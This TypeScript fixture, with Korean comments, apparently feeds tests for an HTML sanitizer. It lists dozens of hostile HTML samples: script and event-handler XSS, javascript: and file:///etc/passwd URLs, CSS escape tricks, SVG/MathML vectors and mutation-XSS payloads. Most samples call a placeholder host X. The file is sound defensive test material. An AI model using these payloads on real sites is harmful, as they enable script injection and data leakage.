/**
 * 문서에 넣어 보는 나쁜 HTML — 정리 규칙의 시험(documents.clean.test.ts)과 브라우저 확인이 같은 묶음을 쓴다. 바깥 주소는 모두 `X` 자리다.
 * 새 우회를 알게 되면 규칙보다 먼저 여기에 더한다
 */
export type BadHtml = { name: string; html: string };

export const badHtml = (X: string): BadHtml[] => [
  // 스크립트
  { name: "script", html: `<script>new Image().src='${X}/script'</script>` },
  {
    name: "script src",
    html: `<script src="${X}/script-src"></script><script type=module src="${X}/module"></script>`,
  },
  { name: "importmap", html: `<script type=importmap>{"imports":{"a":"${X}/im"}}</script>` },
  {
    name: "처리기",
    html: `<img src="data:x" onerror="new Image().src='${X}/onerror'"><body onload="new Image().src='${X}/onload'">`,
  },
  { name: "처리기(대소문자·슬래시)", html: `<IMG/SRC=x/ONERROR="new Image().src='${X}/onerror2'">` },
  {
    name: "details ontoggle",
    html: `<details open ontoggle="new Image().src='${X}/toggle'"><summary>a</summary></details>`,
  },
  {
    name: "javascript 주소",
    html: `<a href="javascript:new Image().src='${X}/js'">a</a><a href="java&#9;script:alert(1)">b</a><a href=" &#1;JaVaScRiPt:alert(1)">c</a>`,
  },
  {
    name: "vbscript·data 주소",
    html: `<a href="vbscript:x">a</a><a href="data:text/html,<script>x()</script>">b</a><a href="blob:${X}/1">c</a><a href="file:///etc/passwd">d</a>`,
  },
  // 미리 받기와 자동 이동
  {
    name: "preconnect",
    html: `<link rel=preconnect href="${X}"><link rel=preconnect crossorigin href="${X}">`,
  },
  {
    name: "dns-prefetch·prefetch·preload",
    html: `<link rel=dns-prefetch href="${X}"><link rel=prefetch href="${X}/pf"><link rel=preload as=image href="${X}/pl"><link rel=modulepreload href="${X}/mp">`,
  },
  {
    name: "stylesheet·icon·manifest",
    html: `<link rel=stylesheet href="${X}/css"><link rel=icon href="${X}/icon"><link rel=manifest href="${X}/mf">`,
  },
  {
    name: "meta refresh",
    html: `<meta http-equiv=refresh content="0;url=${X}/refresh"><p><meta http-equiv="Refresh" content="0;${X}/refresh2">`,
  },
  {
    name: "meta CSP·쿠키",
    html: `<meta http-equiv="Content-Security-Policy" content="default-src *"><meta http-equiv=set-cookie content="a=b">`,
  },
  { name: "base", html: `<base href="${X}/"><img src="rel.png"><a href="rel">a</a>` },
  { name: "link in body", html: `<p>a<link rel=stylesheet href="${X}/body-css"></p>` },
  // 틀과 끼워 넣기
  {
    name: "iframe",
    html: `<iframe src="${X}/iframe"></iframe><iframe srcdoc="<script>parent.x</script><img src='${X}/srcdoc'>"></iframe>`,
  },
  {
    name: "object·embed·applet",
    html: `<object data="${X}/object"><img src="${X}/object-img"></object><embed src="${X}/embed"><applet code="${X}/applet"></applet>`,
  },
  { name: "frameset", html: `<frameset><frame src="${X}/frame"></frameset>` },
  {
    name: "portal·fencedframe",
    html: `<portal src="${X}/portal"></portal><fencedframe src="${X}/ff"></fencedframe>`,
  },
  // 이미지와 미디어
  {
    name: "img",
    html: `<img src="${X}/img"><img src="//${X.replace(/^https?:\/\//, "")}/img2"><img srcset="${X}/srcset 1x"><img src="data:," srcset="${X}/srcset2 2x">`,
  },
  { name: "picture·source", html: `<picture><source srcset="${X}/source"><img src="data:,"></picture>` },
  {
    name: "video·audio·track",
    html: `<video src="${X}/video" poster="${X}/poster" autoplay muted><track src="${X}/track" default></video><audio src="${X}/audio" autoplay></audio>`,
  },
  { name: "input image", html: `<input type=image src="${X}/input-image">` },
  {
    name: "background 속성",
    html: `<table background="${X}/bg-attr"><tr><td background="${X}/td-bg">a</td></tr></table><body background="${X}/body-bg">`,
  },
  {
    name: "ping·download·attribution",
    html: `<a href="${X}/a" ping="${X}/ping" attributionsrc="${X}/attr">a</a><img attributionsrc="${X}/attr2" src="data:,">`,
  },
  {
    name: "lowsrc·dynsrc·longdesc",
    html: `<img lowsrc="${X}/low" dynsrc="${X}/dyn" longdesc="${X}/long" src="data:,">`,
  },
  // CSS
  {
    name: "@import",
    html: `<style>@import "${X}/import1";@import url(${X}/import2);@IMPORT url("${X}/import3") screen;</style>`,
  },
  {
    name: "@import 이스케이프",
    html: `<style>@\\69mport "${X}/import-esc";@im\\port url(${X}/import-esc2);</style>`,
  },
  {
    name: "url()",
    html: `<style>body{background:url(${X}/bg)}p{background:URL( "${X}/bg2" )}li{list-style:url('${X}/li')}a{cursor:url(${X}/cur),auto}</style><p>a<ul><li>b`,
  },
  {
    name: "url() 이스케이프·주석",
    html: `<style>body{background:\\75rl(${X}/bg-esc);background-image:u\\72 l("${X}/bg-esc2")}p{background:u/**/rl(${X}/bg-c)}</style><p>a`,
  },
  {
    name: "image-set·cross-fade·src()",
    html: `<style>body{background:image-set("${X}/iset" 1x)}p{background:-webkit-image-set(url(${X}/wset) 1x)}i{background:cross-fade(url(${X}/cf),red)}b{background:image("${X}/image")}</style><p>a<i>b</i><b>c</b>`,
  },
  {
    name: "변수로 넣는 주소",
    html: `<style>:root{--u:"${X}/var"}body{background:image-set(var(--u) 1x)}p{background:image-set(attr(data-u) 1x)}</style><p data-u="${X}/attr">a`,
  },
  {
    name: "@font-face",
    html: `<style>@font-face{font-family:z;src:url(${X}/font) format("woff2"),url(${X}/font2)}*{font-family:z}</style>가`,
  },
  {
    name: "@namespace·@document",
    html: `<style>@namespace url(${X}/ns);@charset "x";body{color:red}</style>`,
  },
  {
    name: "content·border-image·mask·filter",
    html: `<style>p::before{content:url(${X}/content)}p{border:9px solid;border-image:url(${X}/bi) 1;mask:url(${X}/mask);filter:url(${X}/filter#a);clip-path:url(${X}/clip#a);offset-path:url(${X}/op#a);shape-outside:url(${X}/shape);float:left}</style><p>a`,
  },
  {
    name: "style 속성",
    html: `<p style="background:url(${X}/style-attr)">a</p><p style="background:\\75 rl(${X}/style-esc)">b</p>`,
  },
  { name: "style 을 닫는 글", html: `<style>a{content:"</style><img src=${X}/style-break>"}</style>` },
  // SVG 와 MathML
  {
    name: "svg script·처리기",
    html: `<svg onload="new Image().src='${X}/svg-onload'"><script>new Image().src='${X}/svg-script'</script><script href="${X}/svg-href"/></svg>`,
  },
  {
    name: "svg image·use·feImage",
    html: `<svg><image href="${X}/svg-image" width=9 height=9 /><image xlink:href="${X}/svg-xlink" width=9 height=9 /><use href="${X}/svg-use#a"/><filter id=f><feImage href="${X}/feimage"/></filter><rect width=9 height=9 filter="url(#f)"/></svg>`,
  },
  {
    name: "svg 표현 속성",
    html: `<svg><rect width=9 height=9 fill="url(${X}/fill#a)" filter="url(${X}/f#a)" mask="url(${X}/m#a)" clip-path="url(${X}/c#a)"/><path marker-end="url(${X}/mk#a)" d="M0 0L9 9"/></svg>`,
  },
  {
    name: "svg 링크·애니메이션",
    html: `<svg><a href="javascript:x()"><text y=9>a</text></a><a id=q><animate attributeName=href values="javascript:x()"/><text y=9>b</text></a><set attributeName=onmouseover to="x()"/></svg>`,
  },
  {
    name: "svg style",
    html: `<svg><style>@import "${X}/svg-import";rect{fill:url(${X}/svg-css#a)}</style><rect width=9 height=9 /></svg>`,
  },
  {
    name: "foreignObject",
    html: `<svg><foreignObject width=99 height=99><iframe src="${X}/fo"></iframe><img src="${X}/fo-img"></foreignObject></svg>`,
  },
  {
    name: "data 안의 svg",
    html: `<img src="data:image/svg+xml,<svg xmlns='http://www.w3.org/2000/svg' onload='x()'><image href='${X}/data-svg'/><script>x()</script></svg>"><svg><use href="data:image/svg+xml,<svg id='x' xmlns='http://www.w3.org/2000/svg'><image href='${X}/data-use'/></svg>#x"/></svg><embed src="data:image/svg+xml,<svg/>">`,
  },
  {
    name: "mathml",
    html: `<math href="javascript:x()"><mi xlink:href="${X}/math">a</mi><maction actiontype="statusline#${X}" xlink:href="javascript:x()">b</maction><annotation-xml encoding="text/html"><iframe src="${X}/ann"></iframe></annotation-xml></math>`,
  },
  // 다시 읽을 때 달라지는 것(mXSS)
  { name: "mxss svg style title", html: `<svg></p><style><a id="</style><img src=${X}/mx1 onerror=x()>">` },
  {
    name: "mxss math mglyph",
    html: `<form><math><mtext></form><form><mglyph><style></math><img src=${X}/mx2 onerror=x()>`,
  },
  {
    name: "mxss math annotation",
    html: `<math><mtext><table><mglyph><style><!--</style><img title="--&gt;&lt;img src=${X}/mx3 onerror=x()&gt;">`,
  },
  {
    name: "mxss noscript",
    html: `<noscript><p title="</noscript><img src=${X}/mx4 onerror=x()>"></noscript>`,
  },
  {
    name: "mxss 글자로 읽는 요소",
    html: `<xmp><p title="</xmp><img src=${X}/mx5>"></xmp><noembed><p title="</noembed><img src=${X}/mx6>"></noembed><noframes><p title="</noframes><img src=${X}/mx7>"></noframes><textarea><p title="</textarea><img src=${X}/mx8>"></textarea><title><p title="</title><img src=${X}/mx9>"></title>`,
  },
  {
    name: "mxss template",
    html: `<template><img src="${X}/tpl"><script>x()</script></template><div><template shadowrootmode=open><img src="${X}/shadow"><style>@import "${X}/shadow-css"</style></template></div>`,
  },
  {
    name: "mxss 주석",
    html: `<!--><img src=${X}/mx10>--><!--!><img src=${X}/mx11>--!><img src=${X}/mx12><![CDATA[><img src=${X}/mx13>]]>`,
  },
  {
    name: "mxss svg 안의 title·desc",
    html: `<svg><title><style><img src="</style><img src=${X}/mx14 onerror=x()>"></style></title><desc><img src=${X}/mx15></desc></svg>`,
  },
  {
    name: "mxss table 밖으로 밀기",
    html: `<table><a href="javascript:x()"><img src=${X}/mx16></a><style><td title="</style><img src=${X}/mx17>"></table>`,
  },
  { name: "plaintext", html: `<p>a</p><plaintext><img src=${X}/plain>` },
  // 폼과 target
  {
    name: "form",
    html: `<form action="${X}/form" target=_top><input name=a value=b autofocus><input type=password><button formaction="${X}/formaction" formtarget=_top>보내기</button><input type=submit formaction="${X}/fa2"></form><textarea form=f>a</textarea><select><option>a</select>`,
  },
  {
    name: "target",
    html: `<a href="${X}/t1" target=_top>a</a><a href="${X}/t2" target=_parent rel=opener>b</a><a href="#x" target=_top>c</a>`,
  },
  {
    name: "area",
    html: `<img usemap=#m src="data:,"><map name=m><area href="javascript:x()" shape=default></map>`,
  },
  { name: "사용자 요소·is", html: `<x-a onclick="x()">a</x-a><p is=x-b slot=s part=p nonce=n>b</p>` },
];
